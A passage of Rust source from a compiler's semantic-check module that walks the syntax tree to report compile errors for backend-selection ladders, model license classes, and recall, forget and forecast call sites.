            check_origin_expr(expr, origins, container, violations);
        }
        _ => {}
    }
}

/// Statement-level helper for nested block/match bodies inside the
/// expression walker (lightweight: only the construction sites matter).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_origin_expr_stmt(
    st: &Statement,
    origins: &std::collections::HashMap<String, String>,
    container: &str,
    violations: &mut Vec<OriginViolation>,
) {
    match st {
        Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
            check_origin_expr(value, origins, container, violations);
        }
        Statement::ExprStmt { expr, .. } | Statement::Return { value: expr, .. } => {
            check_origin_expr(expr, origins, container, violations);
        }
        _ => {}
    }
}

/// Semantic-layer wiring: origin violations are loud compile errors.
fn check_media_origin_chain(declarations: &[Declaration], errors: &mut Vec<SpannedError>) {
    validate_origin_decls(declarations, errors);
    for v in media_origin_violations(declarations) {
        errors.push(SpannedError::at(v.message, v.span));
    }
}

/// Public entry for the audit path (№332): declared-origin shape and
/// vocabulary errors — the SAME rules `check_program` applies, so a
/// mis-declared origin is loud on EVERY compile path, not only `mlog
/// check`. An unknown kind/media/label word must never silently no-op:
/// a mis-declared provenance source is a provenance lie (ADR-0164 §3).
pub fn origin_decl_errors(declarations: &[Declaration]) -> Vec<SpannedError> {
    let mut errors = Vec::new();
    validate_origin_decls(declarations, &mut errors);
    errors
}

/// Semantic-layer wiring: the violations are loud compile errors.
fn check_media_handle_opacity(declarations: &[Declaration], errors: &mut Vec<SpannedError>) {
    for v in media_opacity_violations(declarations) {
        errors.push(SpannedError::at(v.message(), v.span));
    }
}

// ── BackendSelect ladder companion check (Наряд №336, ADR-0165 §2.4) ──
//
// A statically-visible `backend_select("class", ["rung", …])` call site
// is verified against the №333 registry SSOT at BUILD time:
//   - the class word must be a §7.6 class;
//   - every rung must resolve in the registry (`find_by_name`);
//   - every rung's class must match the requested class;
//   - rungs must be unique (a rung tried twice is a contract bug);
//   - under `profile device { mode: production }` every rung must be
//     SHA-pinnable — a `ShaPin::PendingNo334` rung is UNVERIFIABLE for
//     the production profile and fails compilation (the §11.2 rule,
//     companion-check precedent).
// Non-literal ladders are not statically verifiable and stay with the
// runtime checks (documented in ADR-0165 §2.4).

fn check_backend_select_ladders(declarations: &[Declaration], errors: &mut Vec<SpannedError>) {
    for v in backend_select_ladder_violations(declarations) {
        errors.push(SpannedError::at(v.message, v.span));
    }
}

// ── License-class × profile permit rule (№839, ADR-0202 §2.3) ────────
//
// The Phase-2 composition rule (the plan's 2.3): "non-osi only in a
// profile that explicitly permits it". The №333 audit gate matches
// WEIGHTS-ID literals; the ladder rungs are backend NAMES — the audit
// lane never sees them (the w1_degrade golden rode that gap). This rule
// closes it at the SELECTION sites: every statically-visible
// `backend_select` ladder rung (by name) and every `vision` model field
// (by weights id) resolves in the №333 registry; a `NonOsi` /
// `Restrictive` (including the unverified default-deny) record whose
// license class is NOT permitted by the program's profile is a LOUD
// refusal BEFORE run, with the dedicated code `LICENSE_CLASS_NOT_ALLOWED`
// (the stable check id on every path — the compile gate, `mlog check`,
// and the audit Category-A companion).
//
// The permit predicate is `ResolvedProfiles::license_allows` — the
// SINGLE decision point shared with the audit gate: `Osi` always; the
// named `allow_license_class` permits (№839); the advisory bridge
// implies the blanket unlock it always carried (backward compat — the
// ADR-0163 surface is unchanged). The default posture (no licensing
// profile) allows `Osi` only; the default-deny (`MODEL_WEIGHTS_UNSAFE`,
// unverified → restrictive) is not weakened — the named permit sits on
// top of it, never instead of it.
//
// Раскладка (the PR report): MODEL_WEIGHTS_UNSAFE = the runtime fetch
// posture (the allowlist + SSRF-guard + SHA-pin, №334 — WHERE weights
// may be loaded from); BACKEND_LICENSE_DISTRIBUTION = the audit lane
// over ALL weights-id literal mentions (the distribution posture);
// THIS rule = the program-level selection posture (which license
// classes the program's backend selections may use, named per class).

/// The stable error code of the №839 rule (the `[CODE]` prefix shape of
/// the compile gates — the №673 family).
pub const CODE_LICENSE_CLASS_NOT_ALLOWED: &str = "LICENSE_CLASS_NOT_ALLOWED";

/// One statically-visible selection whose license class the profile
/// does not permit.
#[derive(Debug, Clone)]
pub struct LicenseClassViolation {
    pub message: String,
    pub span: Span,
}

fn push_license_class_violation(
    profiles: &crate::profile::ResolvedProfiles,
    site: &str,
    backend_name: &str,
    entry: &crate::backends::BackendEntry,
    span: &Span,
    out: &mut Vec<LicenseClassViolation>,
) {
    if profiles.license_allows(entry.license) {
        // №842: the class is permitted — the consumption check rides
        // the SAME site (the fail-closed hygiene BEFORE run). In-tree
        // the site passports ARE the pinned table (the check holds by
        // construction); a future non-table passport source inherits
        // the enforcement. The Refuse class (revoked / digest mismatch /
        // tampered) is a loud refusal; the staleness rides the wave-71
        // Flag mode (the №841 counter + the consumption API render it).
        if let Some(p) = crate::model_passport::passport_for(entry.weights_id) {
            if let Err(refusal) = p.consume(p.digest.as_str(), &crate::model_passport::today_utc())
            {
                let text = refusal.to_string();
                if !matches!(
                    refusal,
                    crate::model_passport::PassportRefusal::Stale { .. }
                ) {
                    out.push(LicenseClassViolation {
                        message: format!(
                            "[PASSPORT_REFUSED] {site}: backend '{backend_name}' — {text}"
                        ),
                        span: span.clone(),
                    });
                }
            }
        }
        return;
    }
    let message = format!(
        "{site}: backend '{backend_name}' resolves to a {} record — \
         license class {} is not permitted by the program's profile \
         (license: {}). Add an explicit permit: 'profile licensing {{ \
         allow_license_class: \"{}\" }}' (the named class unlock, \
         ADR-0202; the default posture allows Osi only). The permit \
         failure is fail-closed before run — the runtime weight gates \
         (MODEL_WEIGHTS_UNSAFE, SHA-pin №334) stay independent.",
        entry.class.as_str(),
        entry.license.as_str(),
        entry.license_note,
        entry.license.as_str(),
    );
    out.push(LicenseClassViolation {
        message: format!("[{}] {}", CODE_LICENSE_CLASS_NOT_ALLOWED, message),
        span: span.clone(),
    });
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_license_class_stmts(
    stmts: &[Statement],
    profiles: &crate::profile::ResolvedProfiles,
    out: &mut Vec<LicenseClassViolation>,
) {
    for st in stmts {
        match st {
            Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
                check_license_class_expr(value, profiles, out)
            }
            Statement::ExprStmt { expr, .. } | Statement::Return { value: expr, .. } => {
                check_license_class_expr(expr, profiles, out)
            }
            Statement::Each { iterable, body, .. }
            | Statement::EachWithIndex { iterable, body, .. } => {
                check_license_class_expr(iterable, profiles, out);
                check_license_class_stmts(body, profiles, out);
            }
            Statement::While {
                condition, body, ..
            } => {
                check_license_class_expr(condition, profiles, out);
                check_license_class_stmts(body, profiles, out);
            }
            Statement::IfElseBlock {
                condition,
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                check_license_class_expr(condition, profiles, out);
                check_license_class_stmts(then_body, profiles, out);
                for (c, b) in else_ifs {
                    check_license_class_expr(c, profiles, out);
                    check_license_class_stmts(b, profiles, out);
                }
                if let Some(eb) = else_body {
                    check_license_class_stmts(eb, profiles, out);
                }
            }
            Statement::IfThen {
                condition, body, ..
            } => {
                check_license_class_expr(condition, profiles, out);
                check_license_class_stmts(body, profiles, out);
            }
            Statement::Match {
                scrutinee,
                arms,
                else_body,
                ..
            } => {
                check_license_class_expr(scrutinee, profiles, out);
                for arm in arms {
                    check_license_class_stmts(arm.body(), profiles, out);
                }
                if let Some(eb) = else_body {
                    check_license_class_stmts(eb, profiles, out);
                }
            }
            _ => {}
        }
    }
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_license_class_expr(
    expr: &Expr,
    profiles: &crate::profile::ResolvedProfiles,
    out: &mut Vec<LicenseClassViolation>,
) {
    match expr {
        Expr::FnCall { name, args, span } => {
            if name == "backend_select" {
                // The same literal-ladder shape the №336 verifier reads:
                // args[0] = the class word, args[1] = the literal list of
                // rung names. Non-literal ladders stay with the runtime.
                let rungs: Option<Vec<String>> = match args.get(1) {
                    Some(Expr::List { items, .. }) => {
                        let mut names = Vec::with_capacity(items.len());
                        let mut literal = true;
                        for i in items {
                            match i {
                                Expr::StringLit { value, .. } => names.push(value.clone()),
                                _ => {
                                    literal = false;
                                    break;
                                }
                            }
                        }
                        literal.then_some(names)
                    }
                    _ => None,
                };
                if let Some(names) = rungs {
                    for name in names {
                        if let Some(entry) = crate::backends::find_by_name(&name) {
                            push_license_class_violation(
                                profiles,
                                "backend_select ladder",
                                &name,
                                entry,
                                span,
                                out,
                            );
                        }
                    }
                }
            }
            for a in args {
                check_license_class_expr(a, profiles, out);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                check_license_class_expr(a, profiles, out);
            }
        }
        Expr::BinaryOp { left, right, .. } => {
            check_license_class_expr(left, profiles, out);
            check_license_class_expr(right, profiles, out);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            check_license_class_expr(condition, profiles, out);
            check_license_class_expr(then_branch, profiles, out);
            check_license_class_expr(else_branch, profiles, out);
        }
        Expr::List { items, .. } => {
            for i in items {
                check_license_class_expr(i, profiles, out);
            }
        }
        Expr::FieldAccess { object, .. } => check_license_class_expr(object, profiles, out),
        Expr::IndexAccess { object, index, .. } => {
            check_license_class_expr(object, profiles, out);
            check_license_class_expr(index, profiles, out);
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                check_license_class_expr(v, profiles, out);
            }
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_license_class_expr(condition, profiles, out);
            check_license_class_stmts(then_body, profiles, out);
            for (c, body) in else_ifs {
                check_license_class_expr(c, profiles, out);
                check_license_class_stmts(body, profiles, out);
            }
            if let Some(eb) = else_body {
                check_license_class_stmts(eb, profiles, out);
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            check_license_class_expr(scrutinee, profiles, out);
            for arm in arms {
                check_license_class_stmts(arm.body(), profiles, out);
            }
            if let Some(eb) = else_body {
                check_license_class_stmts(eb, profiles, out);
            }
        }
        Expr::Try { expr, .. } => check_license_class_expr(expr, profiles, out),
        Expr::ProvBind { inner, .. } => check_license_class_expr(inner, profiles, out),
        Expr::HandleSource { .. }
        | Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. } => {}
    }
}

/// The №839 violations over one program (the shared walker — the
/// compile gate, `mlog check`, and the audit companion read the SAME
/// rule).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn license_class_violations(declarations: &[Declaration]) -> Vec<LicenseClassViolation> {
    let profiles = crate::profile::resolve(declarations);
    let mut out: Vec<LicenseClassViolation> = Vec::new();
    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => check_license_class_stmts(&p.body, &profiles, &mut out),
            Declaration::Tool(t) => {
                for m in &t.methods {
                    check_license_class_stmts(&m.body, &profiles, &mut out);
                }
            }
            Declaration::MlogServer(srv) => {
                for r in &srv.routes {
                    check_license_class_stmts(&r.body, &profiles, &mut out);
                }
                // №1035 (ADR-0227): the WS handler bodies join the walk.
                for body in srv.ws_bodies() {
                    check_license_class_stmts(body, &profiles, &mut out);
                }
            }
            Declaration::Hook(h) => check_license_class_stmts(&h.body, &profiles, &mut out),
            Declaration::Flow(f) => check_license_class_expr(&f.source, &profiles, &mut out),
            Declaration::Vision(v) => {
                // The declaration model field is the canonical reference
                // position (the vision model is a WEIGHTS id — the same
                // key the №333 gate matches).
                if let Some(entry) = crate::backends::find_by_weights_id_ci(&v.model) {
                    push_license_class_violation(
                        &profiles,
                        "vision declaration",
                        &v.model,
                        entry,
                        &v.span,
                        &mut out,
                    );
                }
            }
            _ => {}
        }
    }
    out
}

/// One statically-verifiable ladder defect. `kind` separates the two
/// Category-A check ids: a malformed ladder (BACKEND_SELECT_INVALID)
/// vs a ladder unverifiable for the production device profile
/// (BACKEND_LADDER_UNVERIFIABLE) — ADR-0165 §2.4.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum LadderViolationKind {
    Invalid,
    UnverifiableForProduction,
}

#[derive(Debug, Clone)]
pub struct LadderViolation {
    pub kind: LadderViolationKind,
    pub message: String,
    pub span: Span,
}

/// Public entry for the audit path (№336): the SAME rules `check_program`
/// applies, so a statically-broken ladder is loud on EVERY compile path
/// (`compile_program`/`run_program_with_dir` call `audit_category_a`, not
/// `check_program` — the №332 origin-chain posture).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn backend_select_ladder_violations(declarations: &[Declaration]) -> Vec<LadderViolation> {
    let device_production = crate::profile::resolve(declarations).device_mode_production;
    let mut violations: Vec<LadderViolation> = Vec::new();
    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => {
                check_backend_stmts(&p.body, device_production, &mut violations)
            }
            Declaration::Tool(t) => {
                for m in &t.methods {
                    check_backend_stmts(&m.body, device_production, &mut violations);
                }
            }
            Declaration::MlogServer(srv) => {
                for r in &srv.routes {
                    check_backend_stmts(&r.body, device_production, &mut violations);
                }
                // №1035 (ADR-0227): the WS handler bodies join the walk.
                for body in srv.ws_bodies() {
                    check_backend_stmts(body, device_production, &mut violations);
                }
            }
            Declaration::Flow(f) => {
                check_backend_expr(&f.source, device_production, &mut violations)
            }
            _ => {}
        }
    }
    violations
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn verify_backend_ladder(
    args: &[Expr],
    span: &Span,
    device_production: bool,
    out: &mut Vec<LadderViolation>,
) {
    let push = |out: &mut Vec<LadderViolation>, kind, message: String| {
        out.push(LadderViolation {
            kind,
            message,
            span: span.clone(),
        });
    };
    // The class argument: verified only when literal.
    let class_word = match args.first() {
        Some(Expr::StringLit { value, .. }) => Some(value.clone()),
        _ => None,
    };
    if let Some(word) = &class_word {
        if crate::backends::BackendClass::parse(word).is_none() {
            push(
                out,
                LadderViolationKind::Invalid,
                format!(
                    "backend_select: unknown backend class '{}' (available: stt, tts, omni, vision-understanding, llm, ocr, video-understanding, embodied-sim, timeseries)",
                    word
                ),
            );
        }
    }
    // The ladder argument: verified only when a literal list of strings.
    let rung_names: Option<Vec<String>> = match args.get(1) {
        Some(Expr::List { items, .. }) => {
            let mut names = Vec::with_capacity(items.len());
            let mut literal = true;
            for it in items {
                match it {
                    Expr::StringLit { value, .. } => names.push(value.clone()),
                    _ => {
                        literal = false;
                        break;
                    }
                }
            }
            if literal {
                Some(names)
            } else {
                None
            }
        }
        _ => None,
    };
    let names = match rung_names {
        Some(n) => n,
        None => return, // non-literal ladder: runtime checks own it
    };
    if names.is_empty() {
        push(
            out,
            LadderViolationKind::Invalid,
            "backend_select: ladder is EMPTY — a ladder without rungs cannot \
             fall back (silent fallback forbidden, ADR-0165 §2.1)"
                .to_string(),
        );
        return;
    }
    let mut seen: Vec<&str> = Vec::new();
    for name in &names {
        if seen.contains(&name.as_str()) {
            push(
                out,
                LadderViolationKind::Invalid,
                format!(
                    "backend_select: duplicate ladder rung '{}' — a rung tried \
                     twice is a contract bug, not a fallback",
                    name
                ),
            );
        }
        seen.push(name.as_str());
        let entry = match crate::backends::find_by_name(name) {
            Some(e) => e,
            None => {
                push(
                    out,
                    LadderViolationKind::Invalid,
                    format!(
                        "backend_select: ladder rung '{}' has no registry record \
                         (the №333 registry is the SSOT)",
                        name
                    ),
                );
                continue;
            }
        };
        if let Some(word) = &class_word {
            if let Some(class) = crate::backends::BackendClass::parse(word) {
                if entry.class != class {
                    push(
                        out,
                        LadderViolationKind::Invalid,
                        format!(
                            "backend_select: ladder rung '{}' is class '{}', ladder \
                             serves '{}' (ADR-0165 §2.4)",
                            name,
                            entry.class.as_str(),
                            class.as_str()
                        ),
                    );
                }
            }
        }
        if device_production {
            if let crate::backends::ShaPin::PendingNo334 = entry.pin {
                push(
                    out,
                    LadderViolationKind::UnverifiableForProduction,
                    format!(
                        "backend_select: ladder rung '{}' (weights '{}') is \
                         UNVERIFIABLE for device profile production — the weights \
                         manifest is pending (№334 sha-pin path); a production \
                         ladder may only contain SHA-pinned backends (ADR-0165 §2.4)",
                        name, entry.weights_id
                    ),
                );
            }
        }
    }
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_backend_stmts(stmts: &[Statement], production: bool, out: &mut Vec<LadderViolation>) {
    for st in stmts {
        match st {
            Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
                check_backend_expr(value, production, out)
            }
            Statement::ExprStmt { expr, .. } | Statement::Return { value: expr, .. } => {
                check_backend_expr(expr, production, out)
            }
            Statement::Each { iterable, body, .. }
            | Statement::EachWithIndex { iterable, body, .. } => {
                check_backend_expr(iterable, production, out);
                check_backend_stmts(body, production, out);
            }
            Statement::While {
                condition, body, ..
            } => {
                check_backend_expr(condition, production, out);
                check_backend_stmts(body, production, out);
            }
            Statement::IfElseBlock {
                condition,
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                check_backend_expr(condition, production, out);
                check_backend_stmts(then_body, production, out);
                for (c, b) in else_ifs {
                    check_backend_expr(c, production, out);
                    check_backend_stmts(b, production, out);
                }
                if let Some(eb) = else_body {
                    check_backend_stmts(eb, production, out);
                }
            }
            Statement::IfThen {
                condition, body, ..
            } => {
                check_backend_expr(condition, production, out);
                check_backend_stmts(body, production, out);
            }
            Statement::Match {
                scrutinee,
                arms,
                else_body,
                ..
            } => {
                check_backend_expr(scrutinee, production, out);
                for arm in arms {
                    check_backend_stmts(arm.body(), production, out);
                }
                if let Some(eb) = else_body {
                    check_backend_stmts(eb, production, out);
                }
            }
            _ => {}
        }
    }
}

fn check_backend_expr(expr: &Expr, production: bool, out: &mut Vec<LadderViolation>) {
    match expr {
        Expr::FnCall { name, args, span } => {
            if name == "backend_select" {
                verify_backend_ladder(args, span, production, out);
            }
            for a in args {
                check_backend_expr(a, production, out);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                check_backend_expr(a, production, out);
            }
        }
        Expr::BinaryOp { left, right, .. } => {
            check_backend_expr(left, production, out);
            check_backend_expr(right, production, out);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            check_backend_expr(condition, production, out);
            check_backend_expr(then_branch, production, out);
            check_backend_expr(else_branch, production, out);
        }
        Expr::List { items, .. } => {
            for i in items {
                check_backend_expr(i, production, out);
            }
        }
        Expr::FieldAccess { object, .. } => check_backend_expr(object, production, out),
        Expr::IndexAccess { object, index, .. } => {
            check_backend_expr(object, production, out);
            check_backend_expr(index, production, out);
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                check_backend_expr(v, production, out);
            }
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_backend_expr(condition, production, out);
            check_backend_stmts(then_body, production, out);
            for (c, body) in else_ifs {
                check_backend_expr(c, production, out);
                check_backend_stmts(body, production, out);
            }
            if let Some(eb) = else_body {
                check_backend_stmts(eb, production, out);
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            check_backend_expr(scrutinee, production, out);
            for arm in arms {
                check_backend_stmts(arm.body(), production, out);
            }
            if let Some(eb) = else_body {
                check_backend_stmts(eb, production, out);
            }
        }
        Expr::Try { expr, .. } => check_backend_expr(expr, production, out),
        Expr::ProvBind { inner, .. } => check_backend_expr(inner, production, out),
        Expr::HandleSource { .. }
        | Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. } => {}
    }
}

// ── Naryad №440: the forecast surface companion (the backend_select
//    companion convention, ADR-0165 §2.4 template) ─────────────────────
//
// A statically-visible forecast constructor call site is verified at
// BUILD time:
//   - `series_make` with a literal struct form: the `label` field must
//     parse through the №322 lattice (ADR-0154) — an unknown word is a
//     loud compile error (FORECAST_LABEL_INVALID), never a silent
//     bottom label (under-tainting must be impossible by construction);
//   - `forecast_next` with a literal horizon: it must be a whole
//     number in 1..=1024 (FORECAST_HORIZON_INVALID — the allocation
//     guard, mirrored from the runtime refusal).
// Non-literal call sites are not statically verifiable and stay with
// the runtime checks (documented here, loud there).

/// One statically-verifiable forecast defect (the LadderViolation
/// template; the kind separates the two Category-A check ids).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ForecastViolationKind {
    LabelInvalid,
    HorizonInvalid,
}

#[derive(Debug, Clone)]
pub struct ForecastViolation {
    pub kind: ForecastViolationKind,
    pub message: String,
    pub span: Span,
}

// ── Naryad #442: the recall surface companion ────────────────────────
//
// The same "broken call site must never surface as a runtime surprise"
// posture the forecast surface established (№440): a literal `recall`
// first argument that is NOT textual (the memory address space is
// textual — RECALL_QUERY_INVALID) and a literal min_confidence outside
// 0.0..=1.0 (the threshold contract every backend enforces at runtime
// — RECALL_CONFIDENCE_INVALID) are Category-A compile errors.

#[derive(Debug, Clone)]
pub enum RecallViolationKind {
    QueryInvalid,
    ConfidenceInvalid,
    // №445: the forgetting-surface companions — a literal dry_run flag
    // that is not a Bool (FORGET_DRYRUN_INVALID) and a literal ttl_secs
    // that is not a positive number (RETAIN_TTL_INVALID) are broken
    // call sites, loud on every compile path.
    ForgetDryRunInvalid,
    RetainTtlInvalid,
}

#[derive(Debug, Clone)]
pub struct RecallViolation {
    pub kind: RecallViolationKind,
    pub message: String,
    pub span: Span,
}

/// Public entry for the audit path (№442): the SAME rules the
/// companion applies, so a statically-broken recall call site is loud
/// on EVERY compile path.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn recall_surface_violations(declarations: &[Declaration]) -> Vec<RecallViolation> {
    let mut violations: Vec<RecallViolation> = Vec::new();
    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => check_recall_stmts(&p.body, &mut violations),
            Declaration::Tool(t) => {
                for m in &t.methods {
                    check_recall_stmts(&m.body, &mut violations);
                }
            }
            Declaration::MlogServer(srv) => {
                for r in &srv.routes {
                    check_recall_stmts(&r.body, &mut violations);
                }
                // №1035 (ADR-0227): the WS handler bodies join the walk.
                for body in srv.ws_bodies() {
                    check_recall_stmts(body, &mut violations);
                }
            }
            Declaration::Flow(f) => check_recall_expr(&f.source, &mut violations),
            _ => {}
        }
    }
    violations
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn verify_recall_call(name: &str, args: &[Expr], span: &Span, out: &mut Vec<RecallViolation>) {
    let push = |out: &mut Vec<RecallViolation>, kind, message: String| {
        out.push(RecallViolation {
            kind,
            message,
            span: span.clone(),
        });
    };
    if name != "recall" && name != "forget" && name != "memory_retain_ttl" {
        return;
    }
    // №445: the forget front door — a literal dry_run flag must be a
    // Bool (the runtime refuses non-Bool; catching the literal here
    // makes the broken call site a compile error on EVERY path).
    if name == "forget" {
        match args.get(3) {
            None => {}
            Some(Expr::BoolLit { .. }) => {}
            Some(other) => {
                let got = match other {
                    Expr::StringLit { value, .. } => format!("the string literal \"{}\"", value),
                    Expr::FloatLit { value, .. } => format!("the numeric literal {}", value),
                    _ => "a non-Bool literal".to_string(),
                };
                push(
                    out,
                    RecallViolationKind::ForgetDryRunInvalid,
                    format!(
                        "forget: dry_run must be a Bool literal (true = the №280 preview, no state change) — got {}",
                        got
                    ),
                );
            }
        }
        return;
    }
    // №445: the canon retain(memory, ttl) — a literal ttl_secs must be
    // a positive number (the lifetime contract the runtime enforces).
    if name == "memory_retain_ttl" {
        match args.get(2) {
            Some(Expr::FloatLit { value, .. }) => {
                if !value.is_finite() || *value <= 0.0 {
                    push(
                        out,
                        RecallViolationKind::RetainTtlInvalid,
                        format!(
                            "memory_retain_ttl: ttl_secs {} is outside the lifetime contract (a finite value > 0.0)",
                            value
                        ),
                    );
                }
            }
            Some(Expr::StringLit { value, .. }) => {
                push(
                    out,
                    RecallViolationKind::RetainTtlInvalid,
                    format!(
                        "memory_retain_ttl: ttl_secs must be a number (a finite value > 0.0) — got the string literal \"{}\"",
                        value
                    ),
                );
            }
            Some(Expr::BoolLit { value, .. }) => {
                push(
                    out,
                    RecallViolationKind::RetainTtlInvalid,
                    format!(
                        "memory_retain_ttl: ttl_secs must be a number (a finite value > 0.0) — got the bool literal {}",
                        value
                    ),
                );
            }
            _ => {}
        }
        return;
    }
    // A literal query must be textual (the memory address space is
    // textual; a numeric/bool address is a broken call site).
    match args.first() {
        Some(Expr::StringLit { .. }) | None => {}
        Some(Expr::FloatLit { value, .. }) => {
            push(
                out,
                RecallViolationKind::QueryInvalid,
                format!(
                    "recall: the query must be a String (the memory address space is textual) — got the numeric literal {}",
                    value
                ),
            );
        }
        Some(Expr::BoolLit { value, .. }) => {
            push(
                out,
                RecallViolationKind::QueryInvalid,
                format!(
                    "recall: the query must be a String (the memory address space is textual) — got the bool literal {}",
                    value
                ),
            );
        }
        _ => {}
    }
    // A literal min_confidence must respect the threshold contract
    // (0.0..=1.0 — the runtime guard mirrored at check time).
    if let Some(Expr::FloatLit { value, .. }) = args.get(1) {
        if !value.is_finite() || *value < 0.0 || *value > 1.0 {
            push(
                out,
                RecallViolationKind::ConfidenceInvalid,
                format!(
                    "recall: min_confidence {} is outside the threshold contract (0.0..=1.0)",
                    value
                ),
            );
        }
    }
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_recall_stmts(stmts: &[Statement], out: &mut Vec<RecallViolation>) {
    for st in stmts {
        match st {
            Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
                check_recall_expr(value, out)
            }
            Statement::ExprStmt { expr, .. } | Statement::Return { value: expr, .. } => {
                check_recall_expr(expr, out)
            }
            Statement::Each { iterable, body, .. }
            | Statement::EachWithIndex { iterable, body, .. } => {
                check_recall_expr(iterable, out);
                check_recall_stmts(body, out);
            }
            Statement::While {
                condition, body, ..
            } => {
                check_recall_expr(condition, out);
                check_recall_stmts(body, out);
            }
            Statement::IfElseBlock {
                condition,
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                check_recall_expr(condition, out);
                check_recall_stmts(then_body, out);
                for (c, b) in else_ifs {
                    check_recall_expr(c, out);
                    check_recall_stmts(b, out);
                }
                if let Some(eb) = else_body {
                    check_recall_stmts(eb, out);
                }
            }
            Statement::IfThen {
                condition, body, ..
            } => {
                check_recall_expr(condition, out);
                check_recall_stmts(body, out);
            }
            Statement::Match {
                scrutinee,
                arms,
                else_body,
                ..
            } => {
                check_recall_expr(scrutinee, out);
                for arm in arms {
                    check_recall_stmts(arm.body(), out);
                }
                if let Some(eb) = else_body {
                    check_recall_stmts(eb, out);
                }
            }
            _ => {}
        }
    }
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn check_recall_expr(expr: &Expr, out: &mut Vec<RecallViolation>) {
    match expr {
        Expr::FnCall { name, args, span } => {
            verify_recall_call(name, args, span, out);
            for a in args {
                check_recall_expr(a, out);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                check_recall_expr(a, out);
            }
        }
        Expr::BinaryOp { left, right, .. } => {
            check_recall_expr(left, out);
            check_recall_expr(right, out);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            check_recall_expr(condition, out);
            check_recall_expr(then_branch, out);
            check_recall_expr(else_branch, out);
        }
        Expr::List { items, .. } => {
            for i in items {
                check_recall_expr(i, out);
            }
        }
        Expr::FieldAccess { object, .. } => check_recall_expr(object, out),
        Expr::IndexAccess { object, index, .. } => {
            check_recall_expr(object, out);
            check_recall_expr(index, out);
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                check_recall_expr(v, out);
            }
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            check_recall_expr(condition, out);
            check_recall_stmts(then_body, out);
            for (c, body) in else_ifs {
                check_recall_expr(c, out);
                check_recall_stmts(body, out);
            }
            if let Some(eb) = else_body {
                check_recall_stmts(eb, out);
            }
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            check_recall_expr(scrutinee, out);
            for arm in arms {
                check_recall_stmts(arm.body(), out);
            }
            if let Some(eb) = else_body {
                check_recall_stmts(eb, out);
            }
        }
        _ => {}
    }
}

/// Public entry for the audit path (№440): the SAME rules the
/// companion applies, so a statically-broken forecast call site is
/// loud on EVERY compile path (`compile_program`/`run_program_with_dir`
/// call `audit_category_a`, not `check_program` — the №332 posture).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub fn forecast_surface_violations(declarations: &[Declaration]) -> Vec<ForecastViolation> {
    let mut violations: Vec<ForecastViolation> = Vec::new();
    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => check_forecast_stmts(&p.body, &mut violations),
            Declaration::Tool(t) => {
                for m in &t.methods {
                    check_forecast_stmts(&m.body, &mut violations);
                }
            }
            Declaration::MlogServer(srv) => {
                for r in &srv.routes {
                    check_forecast_stmts(&r.body, &mut violations);
                }
                // №1035 (ADR-0227): the WS handler bodies join the walk.
                for body in srv.ws_bodies() {
